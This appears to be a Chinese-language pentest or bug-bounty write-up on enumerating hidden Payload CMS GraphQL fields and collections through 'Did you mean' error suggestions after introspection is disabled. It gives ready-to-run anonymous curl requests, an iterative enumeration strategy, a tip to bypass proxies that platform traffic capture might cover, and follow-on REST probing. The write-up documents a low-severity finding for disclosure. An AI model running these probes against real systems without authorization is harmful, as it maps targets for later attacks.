# Payload CMS GraphQL：内省关闭后仍可经「Did you mean」错误建议枚举 Query 字段名与隐藏集合

## 前置条件
- 目标 Payload CMS 3.x 的 GraphQL 端点可达（常见 `/api/graphql`，CMS 常独立于主站域）
- 纯匿名：零 Cookie、零凭据、零账号
- 请求带 `Origin: https://<cms 域>`（Payload 的来源校验；缺了常见 403 / CSRF 拒绝）
- `--noproxy '*'` 直连（该主机可能未被平台流量采集覆盖，走代理会改写 body）

## 原理
Payload 的 GraphQL 层（graphql-js）默认开启 `didYouMean` 字段名建议：查询里出现不存在的字段时，错误消息会按字符串相似度回吐相邻的真实字段名。关闭内省（`__schema` 被拒）**不会**关闭这条错误路径，因此形成一条不受内省开关约束的 schema 枚举通道：一次投 1 个形近错名，约收获 5 个真实 Query 字段名。

## 复现步骤

### ⓪ 基线：确认内省确实已关
```bash
CH='https://<cms 域>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -X POST "$CH/api/graphql" \
  -H 'Content-Type: application/json' -H "Origin: $CH" \
  -d '{"query":"{__schema{types{name}}}"}' -w '\n%{http_code} %{size_download}\n'
```
期望：200 + `{"errors":[{"message":"GraphQL introspection is not allowed"}]}`。

### ① 主判据：投形近错名，读 "Did you mean" 列表
```bash
curl -sS --noproxy '*' -A "$UA" -X POST "$CH/api/graphql" \
  -H 'Content-Type: application/json' -H "Origin: $CH" \
  -d '{"query":"query{countGames{totalDocs} countPayloadMigrations{totalDocs} countPayloadFolders{totalDocs}}"}'
```
本例回显（200 / 261B）：
```
Cannot query field "countPayloadMigrations" on type "Query".
Did you mean "countPayloadJobs", "countPromoApplications", "countPayloadFolders", "countPayloadKvs", or "countPromotions"?
```
一次即得 5 个真实字段名。

### ② 迭代：用新字段名做种子继续投
```bash
-d '{"query":"query{countGames{totalDocs} countProviderKeys{totalDocs} countHouseRaces{totalDocs}}"}'
```
本例（200 / 156B）：`Did you mean "countProviders"?`

枚举策略：
- 种子 = 框架约定名（`count<Collection>`）+ 业务词（user / order / promo / provider / export / import / folder / kv / job …）
- 每次挑一个错名，读回约 5 个建议，全部加入候选池（BFS）；对已存在的字段投 `{<field>{totalDocs}}` 可直接确认
- Payload 自动生成 `count<Collection>` 与 `countPayload<Xxx>`，命中率很高

### ③ 从字段名反推集合名，并验证 ACL 掩码
`countPromoApplications` → 集合 `promo-applications`；`countPayloadKvs` → `payload-kvs`；`countPayloadJobs` → `payload-jobs`（Payload 自身内部集合）；`countPayloadFolders` → `payload-folders`。
同一请求里投业务集合计数，本例 `countHouseRaces` / `countExports` / `countImports` / `countHouseAccounts` 全部返回：
```
{"path":["countHouseRaces"],"message":"You are not allowed to perform this action.","extensions":{"statusCode":403}}
```
即泄露的是结构，不是数据 —— 定级 low。

### ④ （可选）把字段名转成 REST 面探测输入
Payload 的 REST 与 GraphQL 共用同一套 access control；拿到集合名后可试 `GET /api/<collection>`、`/api/globals/<slug>`，或用 `imports` / `exports` 类插件端点做 slug 存在性 oracle（同主机常见独立暴露面）。

## 判据汇总
1. `__schema` 返回 "GraphQL introspection is not allowed"（基线）
2. 投不存在字段时 200 + `Cannot query field ... Did you mean "A", "B", ...`（通道成立）
3. 换一个错名仍回吐真实字段名（可迭代）
4. 部分字段能读出 `totalDocs`、部分 403（区分"结构泄露"与"数据泄露"，决定定级）

## 失败时的常见原因
- 内省没关：直接 `__schema` 全量拿，不需要本通道
- 目标关了字段建议（graphql-js `didYouMean` 关闭 / 统一 `formatError` 抹平 message）→ 错误体里没有 "Did you mean"，通道不存在
- 缺 `Origin` 头 → 403 / CSRF 拒绝，误判为"通道关闭"
- 投 snake_case 错名（`count_payload_migrations`）命中率低：按 camelCase 的字符串相似度选种子
- 走代理被改写 body → 一律 `--noproxy '*'`

## 危害面
只披露 schema 结构与隐藏集合名，不产出业务数据、不进内网、不写库。价值在于给后续接口级测试 / ACL 探测提供精确的 schema 地图，省掉逆向；但**不要把它当数据泄露或立足点上报**。